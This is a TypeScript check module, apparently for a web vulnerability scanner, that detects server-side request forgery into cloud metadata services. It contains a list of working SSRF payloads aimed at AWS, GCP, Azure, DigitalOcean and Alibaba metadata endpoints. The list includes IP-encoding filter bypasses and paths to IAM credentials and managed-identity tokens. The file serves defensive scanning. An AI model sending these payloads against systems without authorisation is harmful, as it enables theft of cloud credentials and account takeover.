import { continueWith, defineCheck, done, Severity } from "engine";

import {
  extractParameters,
  hasParameters,
  type Parameter,
} from "../../utils";
import { keyStrategy } from "../../utils/key";
import { Tags } from "../tags";

type State = {
  testParams: Parameter[];
  currentParamIndex: number;
  currentPayloadIndex: number;
};

function hasUrlValue(param: Parameter): boolean {
  const val = param.value;
  return (
    val.startsWith("http://") ||
    val.startsWith("https://") ||
    val.startsWith("/")
  );
}

type PayloadConfig = {
  payload: string;
  provider: string;
  technique: string;
};

const PAYLOADS: PayloadConfig[] = [
  // AWS — standard
  { payload: "http://169.254.169.254/latest/meta-data/", provider: "AWS", technique: "standard IPv4" },
  // AWS — IPv6-mapped
  { payload: "http://[0:0:0:0:0:ffff:169.254.169.254]/latest/meta-data/", provider: "AWS", technique: "IPv6-mapped IPv4" },
  // AWS — octal encoding
  { payload: "http://0251.0376.0251.0376/latest/meta-data/", provider: "AWS", technique: "octal IP encoding" },
  // AWS — decimal encoding
  { payload: "http://2852039166/latest/meta-data/", provider: "AWS", technique: "decimal IP encoding" },
  // AWS — hex encoding
  { payload: "http://0xa9.0xfe.0xa9.0xfe/latest/meta-data/", provider: "AWS", technique: "hex IP encoding" },
  // AWS — DNS rebind / wildcard
  { payload: "http://169.254.169.254.nip.io/latest/meta-data/", provider: "AWS", technique: "nip.io DNS rebind" },
  // AWS — credentials path
  { payload: "http://169.254.169.254/latest/meta-data/iam/security-credentials/", provider: "AWS", technique: "IAM credentials enumeration" },
  // AWS — user-data
  { payload: "http://169.254.169.254/latest/user-data", provider: "AWS", technique: "user-data disclosure" },
  // GCP
  { payload: "http://metadata.google.internal/computeMetadata/v1/", provider: "GCP", technique: "GCP metadata v1" },
  { payload: "http://169.254.169.254/computeMetadata/v1/", provider: "GCP", technique: "GCP metadata via link-local" },
  // Azure
  { payload: "http://169.254.169.254/metadata/instance?api-version=2021-02-01", provider: "Azure", technique: "Azure IMDS" },
  { payload: "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/", provider: "Azure", technique: "Azure managed identity token" },
  // DigitalOcean
  { payload: "http://169.254.169.254/metadata/v1/", provider: "DigitalOcean", technique: "DO metadata" },
  // Alibaba Cloud
  { payload: "http://100.100.100.200/latest/meta-data/", provider: "Alibaba", technique: "Alibaba ECS metadata" },
];

const CLOUD_SIGNATURES = [
  "ami-id",
  "instance-id",
  "iam",
  "security-credentials",
  "computeMetadata",
  "network/interfaces",
  "hostname",
  "local-ipv4",
  "public-ipv4",
  "placement",
  "resourceGroupName",
  "subscriptionId",
  "access_token",
  "token_type",
  "droplet_id",
  "region",
];

export default defineCheck<State>(({ step }) => {
  step("findParameters", (state, context) => {
    const allParams = extractParameters(context);
    const testParams = allParams.filter(hasUrlValue);

    if (testParams.length === 0) {
      return done({ state });
    }

    return continueWith({
      nextStep: "testPayloads",
      state: { ...state, testParams, currentParamIndex: 0, currentPayloadIndex: 0 },
    });
  });

  step("testPayloads", async (state, context) => {
    if (state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }

    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === undefined) return done({ state });

    if (state.currentPayloadIndex >= PAYLOADS.length) {
      return continueWith({
        nextStep: "testPayloads",
        state: {
          ...state,
          currentParamIndex: state.currentParamIndex + 1,
          currentPayloadIndex: 0,
        },
      });
    }

    const payloadConfig = PAYLOADS[state.currentPayloadIndex];
    if (payloadConfig === undefined) return done({ state });

    const testRequestSpec = currentParam.inject(payloadConfig.payload);
    const { request: testRequest, response: testResponse } =
      await context.sdk.requests.send(testRequestSpec);

    if (testResponse !== undefined) {
      const responseBody = testResponse.getBody()?.toText();
      if (responseBody !== undefined) {
        for (const sig of CLOUD_SIGNATURES) {
          if (responseBody.includes(sig)) {
            return done({
              findings: [
                {
                  name: `Cloud Metadata SSRF via ${payloadConfig.provider} in '${currentParam.name}'`,
                  description: `Parameter \`${currentParam.name}\` in ${currentParam.source} allows access to **${payloadConfig.provider}** cloud metadata.\n\n**Technique:** ${payloadConfig.technique}\n\n**Payload used:**\n\`\`\`\n${payloadConfig.payload}\n\`\`\`\n\n**Signature detected:** \`${sig}\`\n\n⚠️ **Critical Impact:** Cloud metadata access can expose IAM credentials, API tokens, and infrastructure details, leading to full cloud account compromise.`,
                  severity: Severity.CRITICAL,
                  correlation: {
                    requestID: testRequest.getId(),
                    locations: [],
                  },
                },
              ],
              state,
            });
          }
        }
      }
    }

    return continueWith({
      nextStep: "testPayloads",
      state: { ...state, currentPayloadIndex: state.currentPayloadIndex + 1 },
    });
  });

  return {
    metadata: {
      id: "ssrf-cloud-metadata",
      name: "Cloud Metadata SSRF",
      description:
        "Detects SSRF leading to cloud metadata access using IP encoding bypasses across AWS, GCP, Azure, DigitalOcean and Alibaba",
      type: "active",
      tags: [Tags.SSRF, Tags.CLOUD],
      severities: [Severity.CRITICAL],
      aggressivity: { minRequests: 1, maxRequests: PAYLOADS.length },
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({ testParams: [], currentParamIndex: 0, currentPayloadIndex: 0 }),
    when: (target) => hasParameters(target),
  };
});
